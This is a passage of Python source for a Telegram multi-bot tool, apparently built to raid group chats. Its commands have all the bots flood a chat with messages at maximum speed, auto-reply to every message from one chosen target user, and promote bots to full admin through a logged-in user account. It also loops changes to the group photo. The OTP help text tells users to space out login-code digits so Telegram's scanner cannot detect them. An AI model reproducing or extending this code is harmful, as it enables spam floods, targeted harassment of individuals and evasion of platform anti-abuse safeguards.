            "↩️ Reply to a message, then use +slide <text>"
        )

    raw_text = (update.message.text or "").strip()
    if raw_text.lower().startswith("+slide"):
        base = raw_text[6:].strip()
    else:
        base = " ".join(context.args) if context.args else ""
    if not base:
        return await update.message.reply_text("Usage: +slide <text>")

    chat_id       = update.effective_chat.id
    target_msg_id = update.message.reply_to_message.message_id
    bots          = [b for b in all_bot_instances if b is not None] or [context.bot]

    async def _bot_slide_worker(bot, stop_event: asyncio.Event):
        while not stop_event.is_set():
            sym1 = random.choice(_SLIDE_SYMS)
            sym2 = random.choice(_SLIDE_SYMS)
            text = f"{sym1} {base} {sym2}"
            try:
                await bot.send_message(
                    chat_id=chat_id,
                    text=text,
                    reply_to_message_id=target_msg_id,
                )
            except RetryAfter as e:
                try:
                    await asyncio.wait_for(stop_event.wait(), timeout=float(e.retry_after))
                except asyncio.TimeoutError:
                    pass
            except (BadRequest, Forbidden, TimedOut, NetworkError):
                pass
            except Exception:
                pass
            try:
                await asyncio.wait_for(stop_event.wait(), timeout=0.05)
            except asyncio.TimeoutError:
                pass

    async def slide_loop(stop_event: asyncio.Event):
        workers = [
            asyncio.create_task(_bot_slide_worker(bot, stop_event))
            for bot in bots
        ]
        try:
            await asyncio.gather(*workers, return_exceptions=True)
        finally:
            for w in workers:
                if not w.done():
                    w.cancel()

    await task_controller.start_task(chat_id, "spam", slide_loop)
    await update.message.reply_text(
        f"⚡ 𝐒𝐋𝐈𝐃𝐄 𝐀𝐂𝐓𝐈𝐕𝐄 ({len(bots)} bots)\n"
        f"💬 Replying with modern symbols at max speed | Stop: /stop"
    )


async def spam_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    +spam <text>
    All bots spam-send the text to the current chat as fast as possible.
    /stopspam to stop.
    """
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.effective_chat or not update.message:
        return
    if not _is_primary_bot(context):
        return

    raw = (update.message.text or "").strip()
    base = _extract_base(raw, ("+spam", "💦spam", "/spam"), context)
    if not base:
        return await update.message.reply_text("Usage: +spam <text>")

    chat_id = update.effective_chat.id
    bots = [b for b in all_bot_instances if b is not None] or [context.bot]

    async def _bot_spam_worker(bot, stop_event: asyncio.Event):
        while not stop_event.is_set():
            try:
                await bot.send_message(chat_id=chat_id, text=base)
            except RetryAfter as e:
                try:
                    await asyncio.wait_for(stop_event.wait(), timeout=float(e.retry_after))
                except asyncio.TimeoutError:
                    pass
            except (BadRequest, Forbidden):
                break
            except (TimedOut, NetworkError):
                pass
            except Exception:
                pass
            try:
                await asyncio.wait_for(stop_event.wait(), timeout=0.05)
            except asyncio.TimeoutError:
                pass

    async def spam_loop(stop_event: asyncio.Event):
        workers = [asyncio.create_task(_bot_spam_worker(bot, stop_event)) for bot in bots]
        try:
            await asyncio.gather(*workers, return_exceptions=True)
        finally:
            for w in workers:
                if not w.done():
                    w.cancel()

    await task_controller.start_task(chat_id, "spam", spam_loop)
    await update.message.reply_text(
        f"💬 💦𝐒𝐏𝐀𝐌 𝐀𝐂𝐓𝐈𝐕𝐄 ({len(bots)} bots)\n"
        f"📨 Text: {base[:40]}\n"
        f"Stop: /stopspam"
    )


async def stopspam_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not update.effective_chat or not update.message:
        return
    stopped = await task_controller.stop_task(update.effective_chat.id, "spam")
    if stopped:
        await update.message.reply_text("🛑 💦 𝐒𝐏𝐀𝐌 𝐒𝐓𝐎𝐏𝐏𝐄𝐃")
    else:
        await update.message.reply_text("No spam running here.")


async def autoreply_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    +autoreply <text>
    Every incoming message in this chat gets an automatic reply with <text>.
    +autoreply (no text) or /stopautoreply to turn off.
    """
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.effective_chat or not update.message:
        return
    if not _is_primary_bot(context):
        return

    raw = (update.message.text or "").strip()
    base = _extract_base(raw, ("+autoreply", "💦autoreply", "/autoreply"), context)
    chat_id = update.effective_chat.id

    if not base:
        if chat_id in autoreply_chats:
            autoreply_chats.pop(chat_id)
            return await update.message.reply_text("🔇 💦 𝐀𝐔𝐓𝐎𝐑𝐄𝐏𝐋𝐘 𝐎𝐅𝐅")
        return await update.message.reply_text("Usage: +autoreply <text>")

    autoreply_chats[chat_id] = base
    await update.message.reply_text(
        f"💬 💦 𝐀𝐔𝐓𝐎𝐑𝐄𝐏𝐋𝐘 𝐎𝐍\n"
        f"📩 Replying to every msg with: {base[:40]}\n"
        f"+autoreply or /stopautoreply to stop"
    )


async def stopautoreply_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not update.effective_chat or not update.message:
        return
    chat_id = update.effective_chat.id
    if chat_id in autoreply_chats:
        autoreply_chats.pop(chat_id)
        await update.message.reply_text("🔇 💦 𝐀𝐔𝐓𝐎𝐑𝐄𝐏𝐋𝐘 𝐒𝐓𝐎𝐏𝐏𝐄𝐃")
    else:
        await update.message.reply_text("No autoreply active here.")


async def targetreply_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    +targetreply <text>  (reply to target user's message)
    Every message from that user gets an automatic reply with <text>.
    +targetreply on the same user (no text) or /stoptargetreply to stop.
    """
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.effective_chat or not update.message:
        return
    if not _is_primary_bot(context):
        return

    raw = (update.message.text or "").strip()
    base = _extract_base(raw, ("+targetreply", "💦targetreply", "/targetreply"), context)
    chat_id = update.effective_chat.id

    target_user = None
    if update.message.reply_to_message and update.message.reply_to_message.from_user:
        target_user = update.message.reply_to_message.from_user

    if not target_user:
        if chat_id in targetreply_chats:
            targetreply_chats.pop(chat_id)
            return await update.message.reply_text("🔇 💦 𝐓𝐀𝐑𝐆𝐄𝐓𝐑𝐄𝐏𝐋𝐘 𝐎𝐅𝐅")
        return await update.message.reply_text(
            "Usage: +targetreply <text> (reply to the target user's message)"
        )

    if is_admin(target_user.id):
        return await update.message.reply_text("❌ Cannot target an admin.")

    if not base:
        if targetreply_chats.get(chat_id, {}).get("uid") == target_user.id:
            targetreply_chats.pop(chat_id)
            return await update.message.reply_text("🔇 💦 𝐓𝐀𝐑𝐆𝐄𝐓𝐑𝐄𝐏𝐋𝐘 𝐎𝐅𝐅")
        return await update.message.reply_text(
            "Usage: +targetreply <text> (reply to the target user's message)"
        )

    name = target_user.username or target_user.first_name or str(target_user.id)
    targetreply_chats[chat_id] = {"uid": target_user.id, "text": base}
    await update.message.reply_text(
        f"🎯 💦 𝐓𝐀𝐑𝐆𝐄𝐓𝐑𝐄𝐏𝐋𝐘 𝐎𝐍\n"
        f"👤 Target: @{name}\n"
        f"📩 Every msg from them → reply: {base[:40]}\n"
        f"+targetreply or /stoptargetreply to stop"
    )


async def stoptargetreply_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not update.effective_chat or not update.message:
        return
    chat_id = update.effective_chat.id
    if chat_id in targetreply_chats:
        targetreply_chats.pop(chat_id)
        await update.message.reply_text("🔇 💦 𝐓𝐀𝐑𝐆𝐄𝐓𝐑𝐄𝐏𝐋𝐘 𝐒𝐓𝐎𝐏𝐏𝐄𝐃")
    else:
        await update.message.reply_text("No targetreply active here.")


try:
    from pyrogram import Client as PyroClient
    from pyrogram.errors import (
        SessionPasswordNeeded, PhoneCodeInvalid, PhoneCodeExpired,
        FloodWait, UserAlreadyParticipant, PeerFlood,
        UserPrivacyRestricted, ChatAdminRequired, UserNotParticipant,
    )
    from pyrogram.types import ChatPrivileges
    _PYRO_AVAILABLE = True
except ImportError:
    _PYRO_AVAILABLE = False

USER_API_FILE = "user_api.json"

def _load_user_api() -> Dict:
    try:
        if os.path.exists(USER_API_FILE):
            with open(USER_API_FILE) as f:
                return json.load(f)
    except Exception:
        pass
    return {}

def _save_user_api(data: Dict):
    try:
        with open(USER_API_FILE, "w") as f:
            json.dump(data, f, indent=2)
    except Exception:
        pass

_user_api: Dict = _load_user_api()
_pyro_client: Optional[Any] = None
_pyro_login_state: Dict = {}


async def _get_pyro():
    global _pyro_client
    if _pyro_client and _pyro_client.is_connected:
        return _pyro_client
    return None


async def _connect_pyro_from_saved() -> bool:
    global _pyro_client
    if not _PYRO_AVAILABLE:
        return False
    api_id    = _user_api.get("api_id")
    api_hash  = _user_api.get("api_hash")
    session   = _user_api.get("session_string")
    if not (api_id and api_hash and session):
        return False
    try:
        client = PyroClient(
            "nc_user",
            api_id=int(api_id),
            api_hash=api_hash,
            session_string=session,
            in_memory=True,
        )
        await client.start()
        _pyro_client = client
        me = await client.get_me()
        print(f"👤 User account: @{me.username or me.first_name} connected")
        return True
    except Exception as e:
        print(f"⚠️  User account auto-connect failed: {e}")
        return False


async def setapi_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    /setapi <api_id> <api_hash>
    Save Telegram API credentials (get from https://my.telegram.org).
    """
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.message or not _is_primary_bot(context):
        return
    if not _PYRO_AVAILABLE:
        return await update.message.reply_text("❌ Pyrogram not installed.")
    args = context.args or []
    if len(args) < 2:
        return await update.message.reply_text(
            "Usage: /setapi <api_id> <api_hash>\n"
            "Get yours → https://my.telegram.org"
        )
    try:
        int(args[0])
    except ValueError:
        return await update.message.reply_text("❌ api_id must be a number.")
    _user_api["api_id"]   = int(args[0])
    _user_api["api_hash"] = args[1]
    _save_user_api(_user_api)
    await update.message.reply_text(
        f"✅ API credentials saved!\n"
        f"Next step: /userlogin <phone number>"
    )


async def userlogin_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    /userlogin +91XXXXXXXXXX
    Start login — Telegram will send you an OTP.
    """
    global _pyro_client
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.message or not _is_primary_bot(context):
        return
    if not _PYRO_AVAILABLE:
        return await update.message.reply_text("❌ Pyrogram not installed.")
    api_id   = _user_api.get("api_id")
    api_hash = _user_api.get("api_hash")
    if not (api_id and api_hash):
        return await update.message.reply_text(
            "❌ Set API first: /setapi <api_id> <api_hash>"
        )
    args = context.args or []
    if not args:
        return await update.message.reply_text(
            "Usage: /userlogin <phone>  e.g. /userlogin +919876543210"
        )
    phone = args[0]
    _user_api["phone"] = phone
    _save_user_api(_user_api)
    try:
        client = PyroClient(
            "nc_login_tmp",
            api_id=int(api_id),
            api_hash=api_hash,
            in_memory=True,
        )
        await client.connect()
        sent = await client.send_code(phone)
        _pyro_login_state["phone"]  = phone
        _pyro_login_state["hash"]   = sent.phone_code_hash
        _pyro_login_state["client"] = client
        await update.message.reply_text(
            f"📲 OTP sent to {phone}!\n"
            f"⚠️ IMPORTANT: Send OTP in PRIVATE DM to the bot only!\n"
            f"Sending OTP in group = Telegram blocks login!\n\n"
            f"➡️ Open bot DM → /userotp <code>\n"
            f"Example: /userotp 12345"
        )
    except Exception as e:
        await update.message.reply_text(f"❌ Failed to send OTP: {e}")


async def userotp_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    /userotp <code>
    Complete login with the OTP you received.
    Must be used in PRIVATE DM with the bot — Telegram blocks OTP if sent in group.
    """
    global _pyro_client
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.message or not _is_primary_bot(context):
        return
    if not _PYRO_AVAILABLE:
        return await update.message.reply_text("❌ Pyrogram not installed.")

    # Block OTP in group chats — Telegram will mark it as "previously shared" and deny login
    if update.effective_chat and update.effective_chat.type != "private":
        try:
            await update.message.delete()
        except Exception:
            pass
        try:
            await update.effective_user.send_message(
                "⛔ OTP group me mat bhejo! Telegram block kar deta hai!\n\n"
                "✅ Yahan private DM me send karo:\n"
                "/userotp <code>"
            )
        except Exception:
            pass
        return

    args = context.args or []
    if not args:
        return await update.message.reply_text(
            "Usage: /userotp <code>\n\n"
            "💡 Tip: Telegram scan se bachne ke liye digits alag karke likhoo:\n"
            "  /userotp 4 9 9 3 6  ← spaces se\n"
            "  /userotp 4-9-9-3-6  ← dashes se\n"
            "  /userotp 4.9.9.3.6  ← dots se\n\n"
            "SMS se OTP chahiye? /usesms use karo pehle!"
        )
    # Strip ALL non-digit chars so user can send "4 9 9 3 6" or "4-9-9-3-6" etc.
    # Telegram's scanner cannot detect spaced/dashed digits as a login code
    raw_input = " ".join(args)
    code      = "".join(c for c in raw_input if c.isdigit())
    if not code:
        return await update.message.reply_text("❌ Sirf digits bhejo. e.g. /userotp 4 9 9 3 6")
    client            = _pyro_login_state.get("client")
    phone             = _pyro_login_state.get("phone")
    phone_code_hash   = _pyro_login_state.get("hash")
    if not (client and phone and phone_code_hash):
        return await update.message.reply_text(
            "❌ No login in progress. Use /userlogin <phone> first."
        )
    try:
        await client.sign_in(phone, phone_code_hash, code)
        session_str = await client.export_session_string()
        _user_api["session_string"] = session_str
        _save_user_api(_user_api)
        real_client = PyroClient(
            "nc_user",
            api_id=int(_user_api["api_id"]),
            api_hash=_user_api["api_hash"],
            session_string=session_str,
            in_memory=True,
        )
        await real_client.start()
        _pyro_client = real_client
        me = await real_client.get_me()
        _pyro_login_state.clear()
        try:
            await client.disconnect()
        except Exception:
            pass
        await update.message.reply_text(
            f"✅ 👤 Logged in as: {me.first_name} (@{me.username or 'N/A'})\n"
            f"User account ready! Check status: /userstatus"
        )
    except SessionPasswordNeeded:
        await update.message.reply_text(
            "🔐 2FA enabled! Send password: /user2fa <password>"
        )
    except (PhoneCodeInvalid, PhoneCodeExpired):
        await update.message.reply_text(
            "❌ Wrong or expired OTP. Try /userlogin again."
        )
    except Exception as e:
        await update.message.reply_text(f"❌ Login failed: {e}")


async def usesms_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    /usesms
    Switch OTP delivery to SMS (bypasses Telegram app blocking).
    Use this after /userlogin if Telegram keeps blocking your OTP.
    """
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.message or not _is_primary_bot(context):
        return
    if not _PYRO_AVAILABLE:
        return await update.message.reply_text("❌ Pyrogram not installed.")

    client          = _pyro_login_state.get("client")
    phone           = _pyro_login_state.get("phone")
    phone_code_hash = _pyro_login_state.get("hash")

    if not (client and phone and phone_code_hash):
        return await update.message.reply_text(
            "❌ Pehle /userlogin <phone> karo, phir /usesms."
        )
    try:
        sent = await client.resend_code(phone, phone_code_hash)
        _pyro_login_state["hash"] = sent.phone_code_hash
        await update.message.reply_text(
            "📱 OTP ab SMS/Call se bheja gaya!\n"
            "Telegram app me code nahi aayega — seedha phone pe aayega.\n\n"
            "Ab /userotp <code> se enter karo.\n"
            "Digits alag karke likhna safe hai:\n"
            "  /userotp 4 9 9 3 6"
        )
    except Exception as e:
        await update.message.reply_text(f"❌ SMS switch failed: {e}")


async def user2fa_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    /user2fa <password>
    Enter your 2FA password to complete login.
    Must be used in PRIVATE DM with the bot only.
    """
    global _pyro_client
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.message or not _is_primary_bot(context):
        return
    if not _PYRO_AVAILABLE:
        return await update.message.reply_text("❌ Pyrogram not installed.")

    # Block 2FA password in group chats — password must never be exposed publicly
    if update.effective_chat and update.effective_chat.type != "private":
        try:
            await update.message.delete()
        except Exception:
            pass
        try:
            await update.effective_user.send_message(
                "⛔ 2FA password group me mat bhejo!\n\n"
                "✅ Yahan private DM me send karo:\n"
                "/user2fa <password>"
            )
        except Exception:
            pass
        return

    args = context.args or []
    if not args:
        return await update.message.reply_text("Usage: /user2fa <password>")
    password = " ".join(args)
    client   = _pyro_login_state.get("client")
    if not client:
        return await update.message.reply_text(
            "❌ No login in progress. Use /userlogin <phone> first."
        )
    try:
        await client.check_password(password)
        session_str = await client.export_session_string()
        _user_api["session_string"] = session_str
        _save_user_api(_user_api)
        real_client = PyroClient(
            "nc_user",
            api_id=int(_user_api["api_id"]),
            api_hash=_user_api["api_hash"],
            session_string=session_str,
            in_memory=True,
        )
        await real_client.start()
        _pyro_client = real_client
        me = await real_client.get_me()
        _pyro_login_state.clear()
        try:
            await client.disconnect()
        except Exception:
            pass
        await update.message.reply_text(
            f"✅ 👤 Logged in as: {me.first_name} (@{me.username or 'N/A'})\n"
            f"User account ready!"
        )
    except Exception as e:
        await update.message.reply_text(f"❌ 2FA failed: {e}")


async def userlogout_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global _pyro_client
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.message or not _is_primary_bot(context):
        return
    client = await _get_pyro()
    if not client:
        return await update.message.reply_text("❌ No user account connected.")
    try:
        await client.log_out()
    except Exception:
        pass
    _pyro_client = None
    _user_api.pop("session_string", None)
    _save_user_api(_user_api)
    await update.message.reply_text("👋 User account logged out.")


async def userstatus_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.message:
        return
    client = await _get_pyro()
    if not client:
        status = (
            "📊 User Account Status:\n"
            f"🔑 API set: {'✅' if _user_api.get('api_id') else '❌'}\n"
            f"📱 Session saved: {'✅' if _user_api.get('session_string') else '❌'}\n"
            f"🔴 Client: NOT connected\n\n"
            f"Setup: /setapi → /userlogin → /userotp"
        )
    else:
        try:
            me = await client.get_me()
            status = (
                f"📊 User Account Status:\n"
                f"✅ Connected as: {me.first_name}\n"
                f"👤 Username: @{me.username or 'N/A'}\n"
                f"📱 Phone: {me.phone_number or 'N/A'}\n"
                f"🆔 ID: `{me.id}`"
            )
        except Exception as e:
            status = f"⚠️ Connected but error getting info: {e}"
    await update.message.reply_text(status, parse_mode="Markdown")


async def addbot_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    /addbot           → auto-add ALL configured bots via userbot (no args needed)
    /addbot @username → add a specific bot by username
    reply to a bot msg + /addbot → add that specific bot
    """
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.effective_chat or not update.message:
        return
    client = await _get_pyro()
    if not client:
        return await update.message.reply_text(
            "❌ User account not connected.\nSetup: /setapi → /userlogin → /userotp"
        )
    chat_id = update.effective_chat.id

    # Specific username(s) provided
    if context.args:
        usernames = [u.lstrip("@") for u in context.args]
        results: List[str] = []
        for uname in usernames:
            try:
                await client.add_chat_members(chat_id, uname)
                results.append(f"✅ @{uname} added")
            except UserAlreadyParticipant:
                results.append(f"ℹ️ @{uname} already in group")
            except Exception as e:
                results.append(f"❌ @{uname}: {type(e).__name__}")
        return await update.message.reply_text("👥 Add Bot:\n" + "\n".join(results))

    # Reply to a specific bot message → add just that bot
    if (update.message.reply_to_message
            and update.message.reply_to_message.from_user
            and update.message.reply_to_message.from_user.username):
        uname = update.message.reply_to_message.from_user.username
        try:
            await client.add_chat_members(chat_id, uname)
            return await update.message.reply_text(f"✅ @{uname} added")
        except UserAlreadyParticipant:
            return await update.message.reply_text(f"ℹ️ @{uname} already in group")
        except Exception as e:
            return await update.message.reply_text(f"❌ @{uname}: {type(e).__name__}")

    # No args, no reply → automatically add ALL configured bots via userbot
    wait_msg = await update.message.reply_text("⏳ Userbot se saare bots add ho rahe hain…")
    results = []
    for bot in all_bot_instances:
        try:
            me    = await bot.get_me()
            uname = me.username
            if not uname:
                continue
            await client.add_chat_members(chat_id, uname)
            results.append(f"✅ @{uname}")
            await asyncio.sleep(0.5)
        except UserAlreadyParticipant:
            try:
                me = await bot.get_me()
                results.append(f"ℹ️ @{me.username} already in")
            except Exception:
                pass
        except Exception as e:
            try:
                me = await bot.get_me()
                results.append(f"❌ @{me.username}: {type(e).__name__}")
            except Exception:
                results.append(f"❌ {type(e).__name__}")
    await wait_msg.edit_text(
        "👥 𝐀𝐮𝐭𝐨 𝐀𝐝𝐝 𝐀𝐥𝐥 𝐁𝐨𝐭𝐬:\n" + ("\n".join(results) if results else "No bots found.")
    )


async def addallbots_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    /addallbots — Add ALL configured bots to this group via user account.
    """
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.effective_chat or not update.message:
        return
    client = await _get_pyro()
    if not client:
        return await update.message.reply_text("❌ User account not connected.")
    chat_id  = update.effective_chat.id
    wait_msg = await update.message.reply_text("⏳ Adding all bots…")
    results: List[str] = []
    for bot in all_bot_instances:
        try:
            me    = await bot.get_me()
            uname = me.username
            if not uname:
                continue
            await client.add_chat_members(chat_id, uname)
            results.append(f"✅ @{uname}")
            await asyncio.sleep(0.5)
        except UserAlreadyParticipant:
            try:
                me = await bot.get_me()
                results.append(f"ℹ️ @{me.username} already in")
            except Exception:
                pass
        except Exception as e:
            try:
                me = await bot.get_me()
                results.append(f"❌ @{me.username}: {type(e).__name__}")
            except Exception:
                results.append(f"❌ Bot error: {type(e).__name__}")
    await wait_msg.edit_text(
        "👥 Add All Bots:\n" + ("\n".join(results) if results else "No results.")
    )


async def promotebot_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    /promotebot @username  or reply to a bot message → promote as full admin.
    """
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.effective_chat or not update.message or not _is_primary_bot(context):
        return
    client = await _get_pyro()
    if not client:
        return await update.message.reply_text("❌ User account not connected.")
    chat_id = update.effective_chat.id
    usernames: List[str] = []
    if context.args:
        usernames = [u.lstrip("@") for u in context.args]
    elif (update.message.reply_to_message
          and update.message.reply_to_message.from_user
          and update.message.reply_to_message.from_user.username):
        usernames = [update.message.reply_to_message.from_user.username]
    if not usernames:
        return await update.message.reply_text(
            "Usage: /promotebot @username  or reply to a bot message"
        )
    _full_admin = ChatPrivileges(
        can_manage_chat=True,
        can_change_info=True,
        can_delete_messages=True,
        can_invite_users=True,
        can_restrict_members=True,
        can_pin_messages=True,
        can_promote_members=True,
        can_manage_video_chats=True,
        is_anonymous=False,
    )
    results: List[str] = []
    for uname in usernames:
        try:
            await client.promote_chat_member(chat_id, uname, privileges=_full_admin)
            results.append(f"✅ @{uname} promoted")
        except ChatAdminRequired:
            results.append(f"❌ @{uname}: I'm not admin here")
        except Exception as e:
            results.append(f"❌ @{uname}: {type(e).__name__}")
    await update.message.reply_text("👑 Promote Bot:\n" + "\n".join(results))


async def promoteallbots_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    /promoteallbots — Promote ALL configured bots as full admins.
    """
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.effective_chat or not update.message or not _is_primary_bot(context):
        return
    client = await _get_pyro()
    if not client:
        return await update.message.reply_text("❌ User account not connected.")
    chat_id  = update.effective_chat.id
    wait_msg = await update.message.reply_text("⏳ Promoting all bots…")
    _full_admin = ChatPrivileges(
        can_manage_chat=True,
        can_change_info=True,
        can_delete_messages=True,
        can_invite_users=True,
        can_restrict_members=True,
        can_pin_messages=True,
        can_promote_members=True,
        can_manage_video_chats=True,
        is_anonymous=False,
    )
    results: List[str] = []
    for bot in all_bot_instances:
        try:
            me    = await bot.get_me()
            uname = me.username
            if not uname:
                continue
            await client.promote_chat_member(chat_id, uname, privileges=_full_admin)
            results.append(f"✅ @{uname}")
            await asyncio.sleep(0.3)
        except Exception as e:
            try:
                me = await bot.get_me()
                results.append(f"❌ @{me.username}: {type(e).__name__}")
            except Exception:
                results.append(f"❌ Bot: {type(e).__name__}")
    await wait_msg.edit_text(
        "👑 Promote All Bots:\n" + ("\n".join(results) if results else "No results.")
    )


async def kickbot_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    /kickbot @username  or reply to a bot message → kick (ban+unban) from group.
    """
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.effective_chat or not update.message or not _is_primary_bot(context):
        return
    client = await _get_pyro()
    if not client:
        return await update.message.reply_text("❌ User account not connected.")
    chat_id = update.effective_chat.id
    usernames: List[str] = []
    if context.args:
        usernames = [u.lstrip("@") for u in context.args]
    elif (update.message.reply_to_message
          and update.message.reply_to_message.from_user
          and update.message.reply_to_message.from_user.username):
        usernames = [update.message.reply_to_message.from_user.username]
    if not usernames:
        return await update.message.reply_text(
            "Usage: /kickbot @username  or reply to a bot message"
        )
    results: List[str] = []
    for uname in usernames:
        try:
            await client.ban_chat_member(chat_id, uname)
            await asyncio.sleep(0.4)
            await client.unban_chat_member(chat_id, uname)
            results.append(f"✅ @{uname} kicked")
        except UserNotParticipant:
            results.append(f"ℹ️ @{uname} not in group")
        except Exception as e:
            results.append(f"❌ @{uname}: {type(e).__name__}")
    await update.message.reply_text("🦶 Kick Bot:\n" + "\n".join(results))


async def kickallbots_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    /kickallbots — Kick ALL configured bots from this group.
    """
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.effective_chat or not update.message or not _is_primary_bot(context):
        return
    client = await _get_pyro()
    if not client:
        return await update.message.reply_text("❌ User account not connected.")
    chat_id  = update.effective_chat.id
    wait_msg = await update.message.reply_text("⏳ Kicking all bots…")
    results: List[str] = []
    for bot in all_bot_instances:
        try:
            me    = await bot.get_me()
            uname = me.username
            if not uname:
                continue
            await client.ban_chat_member(chat_id, uname)
            await asyncio.sleep(0.3)
            await client.unban_chat_member(chat_id, uname)
            results.append(f"✅ @{uname} kicked")
        except Exception as e:
            try:
                me = await bot.get_me()
                results.append(f"❌ @{me.username}: {type(e).__name__}")
            except Exception:
                results.append(f"❌ Bot: {type(e).__name__}")
    await wait_msg.edit_text(
        "🦶 Kick All Bots:\n" + ("\n".join(results) if results else "No results.")
    )


async def creategc_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    /creategc <group name>
    Creates a new Telegram group using your user account,
    invites all configured bots, and sends the invite link here.
    """
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.effective_chat or not update.message or not _is_primary_bot(context):
        return
    client = await _get_pyro()
    if not client:
        return await update.message.reply_text(
            "❌ User account not connected.\nSetup: /setapi → /userlogin → /userotp"
        )
    gc_name = " ".join(context.args).strip() if context.args else ""
    if not gc_name:
        return await update.message.reply_text("Usage: /creategc <group name>")
    wait_msg = await update.message.reply_text(f"⏳ Creating group \"{gc_name}\"…")
    bot_usernames: List[str] = []
    for bot in all_bot_instances:
        try:
            me = await bot.get_me()
            if me.username:
                bot_usernames.append(me.username)
        except Exception:
            pass
    try:
        first_batch = bot_usernames[:1] if bot_usernames else []
        group = await client.create_group(gc_name, first_batch if first_batch else [])
        new_chat_id = group.id
        added: List[str] = []
        if first_batch:
            added.append(f"✅ @{first_batch[0]}")
        for uname in bot_usernames[1:]:
            try:
                await client.add_chat_members(new_chat_id, uname)
                added.append(f"✅ @{uname}")
                await asyncio.sleep(0.5)
            except UserAlreadyParticipant:
                added.append(f"ℹ️ @{uname} already in")
            except Exception as e:
                added.append(f"❌ @{uname}: {type(e).__name__}")
        try:
            link = await client.export_chat_invite_link(new_chat_id)
        except Exception:
            raw_id = str(new_chat_id).replace("-100", "")
            link = f"https://t.me/c/{raw_id}"
        bots_info = "\n".join(added) if added else "No bots added"
        reply = (
            f"🎉 Group Created!\n"
            f"📛 Name: **{gc_name}**\n"
            f"🔗 Link: {link}\n\n"
            f"🤖 Bots added:\n{bots_info}\n\n"
            f"💦 𝘣𝘺 𝐒𝐚𝐬𝐮𝐤𝐞 ⚡"
        )
        await wait_msg.edit_text(reply, parse_mode="Markdown")
    except Exception as e:
        await wait_msg.edit_text(f"❌ Failed to create group: {e}")


# ══════════════════════════════════════════════════════════════════
#  GC PFP (Group Profile Photo) Loop & Controls
# ══════════════════════════════════════════════════════════════════

gcpfp_photos: Dict[int, List[bytes]] = {}


async def _download_tg_photo(bot, file_id: str) -> Optional[bytes]:
    try:
        f   = await bot.get_file(file_id)
        buf = io.BytesIO()
        await f.download_to_memory(out=buf)
        return buf.getvalue()
    except Exception:
        return None


async def gcpfp_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    /gcpfp [delay_seconds]
    Reply to a photo — starts a loop changing the group photo continuously.
    Default delay: 5s. Use /gcpfpadd to add more photos to the rotation.
    """
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.effective_chat or not update.message or not _is_primary_bot(context):
        return
    chat_id = update.effective_chat.id
    delay = 5.0
    if context.args:
        try:
            delay = max(1.0, float(context.args[0]))
        except ValueError:
            pass
    msg   = update.message.reply_to_message or update.message
    photo = None
    if msg.photo:
        photo = msg.photo[-1]
    elif msg.document and getattr(msg.document, "mime_type", "").startswith("image"):
        photo = msg.document
    if not photo:
        return await update.message.reply_text(
            "📸 Reply to a photo with /gcpfp [delay_secs]\n"
            "Example: /gcpfp 3  (changes every 3 seconds)"
        )
    wait_msg = await update.message.reply_text("⬇️ Downloading photo...")
    data = await _download_tg_photo(context.bot, photo.file_id)
    if not data:
        return await wait_msg.edit_text("❌ Photo download failed.")
    gcpfp_photos[chat_id] = [data]
    bots = [b for b in all_bot_instances if b is not None] or [context.bot]

    async def _gcpfp_loop(stop_event: asyncio.Event):
        idx = 0
        while not stop_event.is_set():
            photos = gcpfp_photos.get(chat_id, [])
            if not photos:
                break
            d = photos[idx % len(photos)]
            for bot in bots:
                if stop_event.is_set():
                    break
                try:
                    await bot.set_chat_photo(chat_id, photo=io.BytesIO(d))
                    break
                except Exception:
                    continue
            idx += 1
            try:
                await asyncio.wait_for(stop_event.wait(), timeout=delay)
            except asyncio.TimeoutError:
                pass

    await task_controller.start_task(chat_id, "gcpfp", _gcpfp_loop)
    await wait_msg.edit_text(
        f"🖼 𝐆𝐂 𝐏𝐅𝐏 𝐋𝐎𝐎𝐏 𝐒𝐓𝐀𝐑𝐓𝐄𝐃\n"
        f"⏱ Delay: {delay}s  |  📸 Photos: 1\n"
        f"/gcpfpadd to add more · /stopgcpfp to stop"
    )


async def gcpfpadd_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
